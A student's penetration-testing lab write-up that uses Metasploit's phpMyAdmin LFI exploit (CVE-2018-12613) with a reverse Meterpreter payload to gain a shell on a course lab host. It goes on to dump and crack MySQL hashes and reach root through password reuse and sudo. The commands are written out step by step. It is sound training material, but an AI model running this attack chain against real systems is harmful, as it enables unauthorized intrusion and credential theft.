# SEC-335 Lab 11.1 — Metasploit Framework: nancurunir.shire.org
 
**Date:** April 7, 2026  
**Author:** Wu  
**Target:** nancurunir.shire.org (10.0.5.28)  
**Attacker:** Kali Linux (10.0.17.24)  
**Working Directory:** `~/sec335/week11`
 
---
 
## Table of Contents
 
- [Phase 1 — Reconnaissance](#phase-1--reconnaissance)
  - [1.1 Ping Target](#11-ping-target)
  - [1.2 Nmap Service Scan](#12-nmap-service-scan)
  - [1.3 Web Application Inspection](#13-web-application-inspection)
  - [1.4 Directory Enumeration](#14-directory-enumeration)
- [Phase 2 — Exploitation via Metasploit](#phase-2--exploitation-via-metasploit)
  - [2.1 Start Metasploit](#21-start-metasploit)
  - [2.2 Search for phpMyAdmin Exploits](#22-search-for-phpmyadmin-exploits)
  - [2.3 Select the Module](#23-select-the-module)
  - [2.4 Configure Exploit Options (SET Instructions)](#24-configure-exploit-options-set-instructions)
  - [2.5 Launch the Exploit](#25-launch-the-exploit)
  - [2.6 Verify the Foothold](#26-verify-the-foothold)
- [Phase 3 — Post-Exploitation and Privilege Escalation](#phase-3--post-exploitation-and-privilege-escalation)
  - [3.1 Drop to Shell and Upgrade TTY](#31-drop-to-shell-and-upgrade-tty)
  - [3.2 Dump MySQL Password Hashes](#32-dump-mysql-password-hashes)
  - [3.3 Crack the Root Hash with Hashcat](#33-crack-the-root-hash-with-hashcat)
  - [3.4 Switch to gandalf User](#34-switch-to-gandalf-user)
  - [3.5 Escalate to Root](#35-escalate-to-root)
- [Phase 4 — Reflection](#phase-4--reflection)
 
---
 
## Phase 1 — Reconnaissance
 
### 1.1 Ping Target
 
**Why:** Before scanning, we need to confirm the target is online and reachable from our Kali machine. A failed ping would indicate a network issue or that the target is down, saving us from wasting time on scans that won't return results.
 
**Command:**
```bash
ping -c 3 10.0.5.28
```
 
**Actual Result:** All 3 packets received with ~1.1ms round-trip time, 0% packet loss. Target confirmed alive.
 
**Screenshot:**  


<img width="537" height="249" alt="image" src="https://github.com/user-attachments/assets/8868f939-c71d-4582-9b39-6f3bc1ec84ec" />

---
 
### 1.2 Nmap Service Scan
 
**Why:** We need to identify what services are running on the target, their versions, and which ports are open. This information determines our attack surface and helps us choose the right exploit. Version detection (`-sV`) is critical because vulnerabilities are version-specific.
 
**Command:**
```bash
nmap -sV -p 22,80,443 10.0.5.28
```
 
**Actual Result:**
 
| Port | State | Service | Version |
|------|-------|---------|---------|
| 22/tcp | filtered | ssh | — |
| 80/tcp | open | http | Apache httpd 2.4.52 (Ubuntu) |
| 443/tcp | filtered | https | — |
 
Only port 80 is open. SSH and HTTPS are filtered, meaning they exist but are blocked by a firewall. This is different from Activity 4 where the same IP ran Apache 2.2.15 on CentOS with SSH open — the target has been rebuilt.
 
**Screenshot:**  

<img width="789" height="285" alt="image" src="https://github.com/user-attachments/assets/b511b62e-6029-4c28-88b2-cea14c016032" />
 
---
 
### 1.3 Web Application Inspection
 
**Why:** Before running automated tools, we manually inspect the web server to gather intelligence. Homepage content often leaks usernames, password hints, software versions, or other OSINT that helps with credential guessing and exploit selection.
 
**Command:**
```bash
curl -s http://10.0.5.28/
```
 
**Actual Result:** The page displayed a "Gandalf Bio" with the text: "Gandalf is a legendary wizard of Middle-earth! His preferred weapons are his wizard staff, glamdring, and narya!" An image file was named `shallnotpass.gif`. This gives us:
- **Username candidate:** gandalf (from the page content)
- **Password candidates:** shallnotpass, glamdring, narya, wizardstaff (from text and image filename)
 
This is the same homepage seen in Lab 10.2, confirming we are working with the nancurunir target.
 
We also checked whether the old Shellshock CGI endpoint from Activity 4 still existed:
 
```bash
curl -s http://10.0.5.28/cgi-bin/status
```
 
**Result:** 404 Not Found — the CGI endpoint no longer exists on this rebuilt target. Shellshock is not viable here.
 
**Screenshot:**  

<img width="1158" height="323" alt="image" src="https://github.com/user-attachments/assets/db15265b-ac38-4661-a6df-a5c3f7204f31" />
 
---
 
### 1.4 Directory Enumeration
 
**Why:** Directory enumeration discovers hidden paths, admin panels, and applications that aren't linked from the homepage. Tools like dirb brute-force common directory names against the web server to find accessible content.
 
**Command:**
```bash
dirb http://10.0.5.28 /usr/share/wordlists/dirb/common.txt
```
 
**Actual Result:** dirb identified `/phpmyadmin/` as an accessible directory, along with `server-status` (403 Forbidden). The phpMyAdmin installation was confirmed at `http://10.0.5.28/phpmyadmin/`, and from Lab 10.2 we know it runs version 4.8.1 — vulnerable to CVE-2018-12613.
 
**Screenshot:**  

<img width="614" height="993" alt="image" src="https://github.com/user-attachments/assets/0b6efe3e-67bd-472a-b861-bd0a88f9fd8f" />
 
---
 
## Phase 2 — Exploitation via Metasploit
 
### 2.1 Start Metasploit
 
**Why:** The Metasploit Framework is a modular exploitation platform that packages known exploits, payloads, and post-exploitation tools into a single interface. Unlike Lab 10.2 where we used a standalone Python exploit (50457.py) and manual netcat listener, Metasploit handles payload delivery, listener setup, and session management automatically.
 
**Command:**
```bash
msfconsole
```
 
**Actual Result:** Metasploit v6.4.50-dev loaded with 2495 exploits, 1283 auxiliary modules, 393 post modules, 1607 payloads, 49 encoders, 13 nops, and 9 evasion modules.
 
**Screenshot:**  

<img width="678" height="573" alt="image" src="https://github.com/user-attachments/assets/be6ffcb6-ffaf-41c6-8062-d96294f4638b" />
 
---
 
### 2.2 Search for phpMyAdmin Exploits
 
**Why:** Metasploit organizes exploits into modules. We need to search the module database to find one that targets phpMyAdmin 4.8.1 and CVE-2018-12613. The `search` command queries all available modules by keyword.
 
**Command:**
```
search phpmyadmin
```
 
**Actual Result:** The search returned 14 modules. The relevant one was:
 
| # | Module | Rank | Description |
|---|--------|------|-------------|
| 8 | exploit/multi/http/phpmyadmin_lfi_rce | good | phpMyAdmin Authenticated Remote Code Execution |
 
Module #8 matched our target — it exploits CVE-2018-12613, the same vulnerability we exploited manually in Lab 10.2 using 50457.py. The disclosure date (2018-06-19) aligns, and it is ranked "good" with the Check capability set to "Yes", meaning it can verify the vulnerability before exploitation.
 
**Screenshot:**  

<img width="1261" height="486" alt="image" src="https://github.com/user-attachments/assets/e5ad6da6-4a66-4f89-8c9c-2de22747b6e8" />
 
---
 
### 2.3 Select the Module
 
**Why:** After identifying the right module, we need to load it and review its configurable options. The `show options` command displays all required and optional parameters so we know what to configure before launching the exploit.
 
**Commands:**
```
use 8
show options
```
 
**Actual Result:** The module loaded and auto-selected `php/meterpreter/reverse_tcp` as the default payload. Key options displayed:
 
- **RHOSTS** — target IP (required, not yet set)
- **USERNAME** — defaults to `root` (needs to change to `gandalf`)
- **PASSWORD** — not set (needs `shallnotpass`)
- **TARGETURI** — defaults to `/phpmyadmin/` (correct for our target)
- **LHOST** — auto-detected as `10.0.17.24` (our Kali IP, correct)
- **LPORT** — defaults to `4444`
 
The payload `php/meterpreter/reverse_tcp` is appropriate because the target runs PHP (phpMyAdmin is a PHP application), and a reverse TCP Meterpreter provides a full-featured interactive session that connects back to our attacker machine.
 
**Screenshot:**  

<img width="1165" height="571" alt="image" src="https://github.com/user-attachments/assets/3243a8b0-dddb-4b17-a9f4-b74aea852a4f" />
 
---
 
### 2.4 Configure Exploit Options (SET Instructions)
 
**Why:** The module needs to know the target IP and valid credentials to authenticate to phpMyAdmin before exploiting the LFI vulnerability. We obtained the credentials from OSINT on the homepage (username `gandalf`) and the image filename hint (`shallnotpass`).
 
**Commands:**
```
set RHOSTS 10.0.5.28
set USERNAME gandalf
set PASSWORD shallnotpass
```
 
**Actual Result:** All three options set successfully:
- `RHOSTS => 10.0.5.28`
- `USERNAME => gandalf`
- `PASSWORD => shallnotpass`
 
**Full Configuration Summary:**
 
| Option | Value | How Determined |
|--------|-------|----------------|
| RHOSTS | 10.0.5.28 | nmap target IP |
| USERNAME | gandalf | OSINT from homepage |
| PASSWORD | shallnotpass | OSINT from image filename |
| TARGETURI | /phpmyadmin/ | dirb discovery (default was correct) |
| LHOST | 10.0.17.24 | Auto-detected Kali IP |
| LPORT | 4444 | Default Metasploit listener port |
| PAYLOAD | php/meterpreter/reverse_tcp | Auto-selected (PHP target) |
 
**Screenshot:**  

<img width="587" height="139" alt="image" src="https://github.com/user-attachments/assets/d8814159-750f-485d-adc3-52d4ef47c905" />
 
---
 
### 2.5 Launch the Exploit
 
**Why:** With all options configured, the `exploit` command triggers the full attack chain: Metasploit authenticates to phpMyAdmin with the provided credentials, injects PHP code into the session file via the LFI vulnerability (CVE-2018-12613), and sets up a reverse TCP listener on our Kali machine to catch the incoming Meterpreter connection.
 
**Command:**
```
exploit
```
 
**Actual Result:** The exploit succeeded:
1. Started reverse TCP handler on `10.0.17.24:4444`
2. Sent stage (40004 bytes) to `10.0.17.3`
3. **Meterpreter session 1 opened** (`10.0.17.24:4444 → 10.0.17.3:59454`)
4. A warning appeared: "Failed to drop database cvbwz. Might drop when your session closes." — This is a benign cleanup message. The exploit creates a temporary database during the attack, and this warning means the cleanup failed. It does not affect the session.
 
The `meterpreter >` prompt appeared, confirming we have an active session on the target.
 
**Screenshot:**  

<img width="821" height="138" alt="image" src="https://github.com/user-attachments/assets/7452bd0c-10f8-4eef-be75-9230a5c12be5" />
 
---
 
### 2.6 Verify the Foothold
 
**Why:** After gaining a session, we need to confirm where we are — what user we're running as, what OS the target runs, and the hostname. This verifies the exploit worked correctly and gives us information needed to plan privilege escalation.
 
**Commands:**
```
sysinfo
getuid
```
 
**Actual Result:**
 
| Field | Value |
|-------|-------|
| Computer | nancurunir |
| OS | Linux nancurunir 5.15.0-43-generic #46-Ubuntu SMP x86_64 |
| Meterpreter | php/linux |
| Server Username | www-data |
 
Confirmed: we are `www-data` on nancurunir, running Ubuntu with kernel 5.15.0-43. This is our foothold — **Deliverable 1 is satisfied.**
 
**Screenshot:**  

<img width="809" height="125" alt="image" src="https://github.com/user-attachments/assets/80b03ced-f9be-4697-8f45-52e43323e677" />
 
---
 
## Phase 3 — Post-Exploitation and Privilege Escalation
 
### 3.1 Drop to Shell and Upgrade TTY
 
**Why:** Meterpreter provides useful commands, but for privilege escalation we need a standard Linux shell. The `shell` command drops us into a raw shell on the target. However, raw shells lack a proper terminal (TTY), which means interactive commands like `su` (switch user) will hang because they can't display a password prompt. The Python pty upgrade spawns a proper pseudo-terminal that fixes this issue — a lesson learned from Lab 10.2 where `su` hung until the TTY was upgraded.
 
**Commands:**
```
shell
python3 -c 'import pty; pty.spawn("/bin/bash")'
```
 
**Actual Result:** Shell dropped successfully with "Process 85511 created. Channel 0 created." After the TTY upgrade, the prompt changed to `www-data@nancurunir:/usr/share/phpmyadmin$` — confirming we now have an interactive terminal.
 
**Screenshot:**  

<img width="407" height="97" alt="image" src="https://github.com/user-attachments/assets/b2c669c6-930d-4948-aa77-32de95471516" />
 
---
 
### 3.2 Dump MySQL Password Hashes
 
**Why:** We already have valid MySQL credentials (`gandalf:shallnotpass`) from the phpMyAdmin login. MySQL stores password hashes in the `mysql.user` table. If we can extract the root hash and crack it, the password might be reused for the `gandalf` system account (password reuse is extremely common). In modern MySQL/MariaDB, the hash column is called `authentication_string`, not the older `password` column.
 
**Command:**
```bash
mysql -u gandalf -pshallnotpass -e "SELECT user, authentication_string FROM mysql.user;"
```
 
**Actual Result:** The query returned hashes for multiple users. The key finding:
 
| User | Hash |
|------|------|
| root | *2B72EB4F3B82A23BA9987F76675B83FE9FE8DDC8 |
| gandalf | $A$005$-A-~p!OqJ{EeV... (caching_sha2 format) |
| debian-sys-maint | $A$005$\... (caching_sha2 format) |
 
The root hash starts with `*` followed by a hex string — this is a MySQL 4.1+ double SHA1 hash (hashcat mode 300). The gandalf and debian-sys-maint hashes use the newer caching_sha2_password plugin, which is harder to crack. We'll focus on the root hash.
 
**Screenshot:**  

<img width="1061" height="238" alt="image" src="https://github.com/user-attachments/assets/78a89d4a-16f4-4bb1-b0d2-d5d46f6b71f5" />
 
---
 
### 3.3 Crack the Root Hash with Hashcat
 
**Why:** The MySQL root hash needs to be cracked offline using a wordlist attack. Hashcat is faster than John the Ripper for this purpose on our system. Important: the leading `*` must be stripped from the hash before using hashcat mode 300, otherwise hashcat throws a "token length" error — a lesson learned from Lab 10.2.
 
**Commands (run in a second Kali terminal):**
```bash
echo "2B72EB4F3B82A23BA9987F76675B83FE9FE8DDC8" > /home/wu/sec335/week11/hash.txt
hashcat -m 300 /home/wu/sec335/week11/hash.txt /usr/share/wordlists/rockyou.txt
hashcat -m 300 /home/wu/sec335/week11/hash.txt --show
```
 
**Actual Result:** Hashcat reported the hash was already in the potfile from Lab 10.2. Using `--show` revealed:
 
```
2b72eb4f3b82a23ba9987f76675b83fe9fe8ddc8:gandalfthewhite
```
 
**Cracked password: `gandalfthewhite`**
 
**Screenshot:**  

<img width="1157" height="366" alt="image" src="https://github.com/user-attachments/assets/e5b36d4c-ab1a-452c-9512-aacce900b285" />
<img width="480" height="135" alt="image" src="https://github.com/user-attachments/assets/19e5b8a6-7f5b-4633-ac36-f7a8e1fbe170" />
 
---
 
### 3.4 Switch to gandalf User
 
**Why:** The cracked MySQL root password `gandalfthewhite` might also be the password for the `gandalf` Linux system account (password reuse). If we can switch to gandalf, we might gain access to sudo privileges or other elevated permissions. The `su` command only works because we upgraded to a proper TTY in step 3.1 — without it, `su` would hang indefinitely.
 
**Command:**
```bash
su gandalf
Password: gandalfthewhite
```
 
**Actual Result:** Password accepted. The prompt changed to `$`, and running `whoami` confirmed we are now `gandalf`. Running `hostname` confirmed we are still on `nancurunir`.
 
**Screenshot:**  

<img width="441" height="95" alt="image" src="https://github.com/user-attachments/assets/3cc4d994-03d9-4e25-ba1e-9f3f67ad61c6" />
 
---
 
### 3.5 Escalate to Root
 
**Why:** As gandalf, we check whether this user has sudo privileges. In Lab 10.2, gandalf had unrestricted sudo access (`(ALL : ALL) ALL`), meaning they can run any command as root. If this is still the case, `sudo su` will give us a root shell.
 
**Command:**
```bash
sudo su
```

**Actual Result:** After entering the password, the expected DNS warning appeared ("sudo: unable to resolve host nancurunir: Temporary failure in name resolution"), and the prompt changed to `root@nancurunir:/usr/share/phpmyadmin#`. We have **full root access**.
 
**Screenshot:**  

<img width="642" height="258" alt="image" src="https://github.com/user-attachments/assets/ecff37cf-54bf-47dd-bb84-1889c986b22b" />
 
---
 
## Phase 4 — Reflection
 
### Metasploit vs. Hand-Crafted Exploits
 
In Lab 10.2, I exploited this exact same target (nancurunir, 10.0.5.28, phpMyAdmin 4.8.1, CVE-2018-12613) using a completely manual approach:
 
1. Used `searchsploit` to find and download exploit 50457.py
2. Ran the Python script manually with specific command-line arguments
3. Set up a separate netcat listener (`nc -lvnp 4444`) in a second terminal
4. Caught the reverse shell and manually upgraded the TTY
5. Every step required understanding what was happening at the protocol level
 
In Lab 11.1 with Metasploit, the same exploit chain was reduced to:
 
1. `search phpmyadmin` → found the module
2. `use 8` → loaded the module
3. `set RHOSTS/USERNAME/PASSWORD` → configured three options
4. `exploit` → got a Meterpreter session with zero manual setup
 
**Advantages of Metasploit:**
- Dramatically faster — the entire exploit took under 2 minutes from search to shell
- No need to manage a separate listener or handle payload encoding
- Meterpreter provides built-in post-exploitation tools (sysinfo, file upload, session management)
- If the session dies, `sessions -i 1` can sometimes reconnect without re-exploiting
- Module database is searchable and well-documented with `info` command
 
**Disadvantages of Metasploit:**
- The exploit runs as a black box — without reading the Ruby module source, I wouldn't know how the LFI is triggered (session file injection via SQL query → file inclusion via manipulated index.php parameter)
- Metasploit modules don't always exist for every CVE — in those cases, manual exploitation is the only option
- Over-reliance on Metasploit creates the "script-kiddie" problem described in the lab introduction: using a tool without understanding the underlying vulnerability
- Metasploit's footprint is larger and more detectable by security monitoring tools compared to a simple Python script
 
**Key Takeaway:** Both approaches have their place. In a real penetration test, Metasploit is valuable for speed and reliability during time-limited engagements. But the ability to exploit vulnerabilities manually — as practiced in Labs 4, 10.2, and earlier activities — is what separates a professional penetration tester from a script kiddie. Understanding the "why" behind the exploit matters as much as getting the shell.
 
### Post-Exploitation Was Identical
 
Regardless of whether the initial foothold was gained via Metasploit or the manual Python exploit, the post-exploitation steps were exactly the same: TTY upgrade → MySQL hash dump → hashcat cracking → su gandalf → sudo su → root. The framework only automates the initial access phase; privilege escalation still required manual enumeration and the same technical skills from Lab 10.2.